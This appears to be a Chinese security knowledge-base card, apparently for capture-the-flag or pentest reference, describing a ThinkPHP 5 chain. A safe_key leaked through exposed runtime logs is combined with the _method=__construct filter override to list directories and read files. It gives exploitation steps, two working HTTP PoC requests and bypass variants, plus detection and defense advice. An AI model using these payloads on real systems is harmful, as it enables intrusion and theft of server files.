---
id: web-php-framework-thinkphp5-runtime-log-safekey-filter-chain-scandir
title: ThinkPHP 5 日志泄露 safe_key 绕过入口限制 + _method=__construct filter 多段链：scandir 列目录、var_dump 回显数组、show_source 读文件
type: scenario
domain: web
path: web/php/framework
technique: thinkphp5-runtime-log-safekey-filter-chain-scandir-var-dump
tags:
- php
- thinkphp
- information-disclosure
- log
- rce
- method-override
- filter-chain
- scandir
- file-read
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1250
  verified_at: '2026-12-14T13:07:03+08:00'
  notes: 已对照原文核对 runtime/log 泄露 safe_key、filter[]=scandir+var_dump 多段链与 show_source 读文件；dedup_review 理由成立
url: /docs/web/php/framework/web-php-framework-thinkphp5-runtime-log-safekey-filter-chain-scandir/
draft: false
kb_aliases:
- TP5 日志泄露 safe_key
- runtime/log 泄露访问口令
- filter 多段链 scandir var_dump
- TP5 method RCE 数组回显
- disable_functions 下的 TP5 文件读取
---

## 一句话结论

ThinkPHP 5 应用把 `runtime/log/YYYYMM/DD.log` 暴露在 Web 根下，日志的 `[PARAM]` 段泄露了入口校验参数 `safe_key`；带上该参数即可通过“非安全页面”拦截，随后用 `_method=__construct` 覆盖 Request 的 `filter` 属性，构造 `filter[]=scandir&get[]=/&filter[]=var_dump` 多段过滤链——scandir 先把路径变成数组、var_dump 再把数组打印出来，从而在命令执行函数被禁用、PHP 标签与 php://filter 被过滤的环境里完成目录枚举与文件读取。

## 原理

- **日志泄露访问口令**：TP5 开启调试/文件日志后，请求参数会写入 `runtime/log/YYYYMM/DD.log`；日志可直读时，攻击者按日期枚举路径即可看到此前请求的 `[PARAM]`，其中包含站点入口要求的 `safe_key`。
- **safe_key 只是入口门槛**：应用在进入框架前检查该参数，缺失则跳转 `not_safe.html`；参数值来自日志，等于把访问口令交给了攻击者，但这只是前置条件，不是最终漏洞。
- **method RCE 覆盖 filter**：TP5 处理 `_method` 时动态调用 `$this->{$method}($_POST)`；`_method=__construct` 以整份 POST 数组重构造 Request，`filter`、`method`、`get`、`server` 等属性被攻击者控制。
- **filter 数组按序执行**：框架对请求参数值依次应用 `filter` 中的每个回调。`filter[]=scandir&get[]=/` 得到根目录数组；再追加 `filter[]=var_dump`，var_dump 接收数组并直接输出，解决 scandir 返回数组无法回显的问题。
- **为什么选这些函数**：环境禁用了 system、shell_exec、exec、proc_open、passthru 等命令执行函数，并过滤 `file` 关键字、`<?php`/`<?=` 短标签与 `php://filter`；`scandir`（列目录）、`show_source`（读文件并输出）、`var_dump`（回显任意类型）仍可用，足以完成信息收集与敏感文件读取。
- **成立边界**：TP5 存在 method RCE 注入点且 `__construct` 未被 WAF 拦截；runtime/log 可直读；`scandir`/`show_source`/`var_dump` 未被禁用。

## 触发条件

- 目标为 ThinkPHP 5 应用，`runtime/log` 目录可 HTTP 直读，日志包含带 `safe_key` 的历史请求。
- `_method` 动态调用未修复，且 `filter` 属性可被 `__construct` 覆盖。
- `disable_functions` 禁用了命令执行函数，但未禁用 `scandir`/`show_source`/`var_dump`。
- 已知或可猜出日志日期目录（如 `runtime/log/201910/02.log`）。

## 利用步骤

1. 枚举 `runtime/log/YYYYMM/DD.log`，读取日志中的 `[PARAM]`，取得 `safe_key` 值。
2. 带 `?safe_key=<值>` 访问站点，确认不再跳转 `not_safe.html`，并记录 TP 版本。
3. 提交 method RCE 链列根目录：
   `_method=__construct&method=get&server[]=1&filter[]=scandir&get[]=/&filter[]=var_dump`
4. 改为 `get[]=/home` 列出目标目录，找到 flag/配置文件。
5. 用 `filter[]=show_source` 读取目标文件：`get[]=/home/flag_xxx.txt&filter[]=show_source`。
6. 也可用 `file_get_contents`+`var_dump`、`glob`+`var_dump` 等组合替代。

## PoC

```http
POST /public/index.php?safe_key=<log泄露值> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&server[]=1&filter[]=scandir&get[]=/&filter[]=var_dump
```

```http
POST /public/index.php?safe_key=<log泄露值> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&server[]=1&filter[]=show_source&get[]=/home/flag_xxx.txt
```

## 变体与关联

- 关联：ThinkPHP 5 `_method=__construct&filter=call_user_func&get[]=phpinfo` 的零参函数调用变体；本卡在其基础上用 filter 数组串联两个函数解决“数组无回显”。
- 关联：`runtime/log` 直读的信息泄露手法；本卡把日志中的参数直接转化为入口口令。
- 变体：`scandir` 可换 `glob`，`var_dump` 可换 `print_r`/`var_export`；读文件可换 `file_get_contents`+`var_dump`、`highlight_file`、`show_source`。
- 变体：若 `__construct` 被 WAF 拦截，可改用 `_method=filter` 注册过滤链等改造链。

## 检测与防御

- 检测：审计 TP5 版本与 `_method` 处理；WAF/日志关注 `_method=__construct`、`filter[]=scandir`、`filter[]=var_dump`、`show_source` 等组合；检查 `runtime/log` 是否可直读。
- 防御：升级 ThinkPHP 修复 method RCE；禁止 Web 访问 `runtime` 目录并关闭生产环境调试日志；`disable_functions` 同时禁用 `scandir`、`show_source`、`file_get_contents` 等文件函数或使用 open_basedir；入口校验不要使用可被日志记录的静态口令。
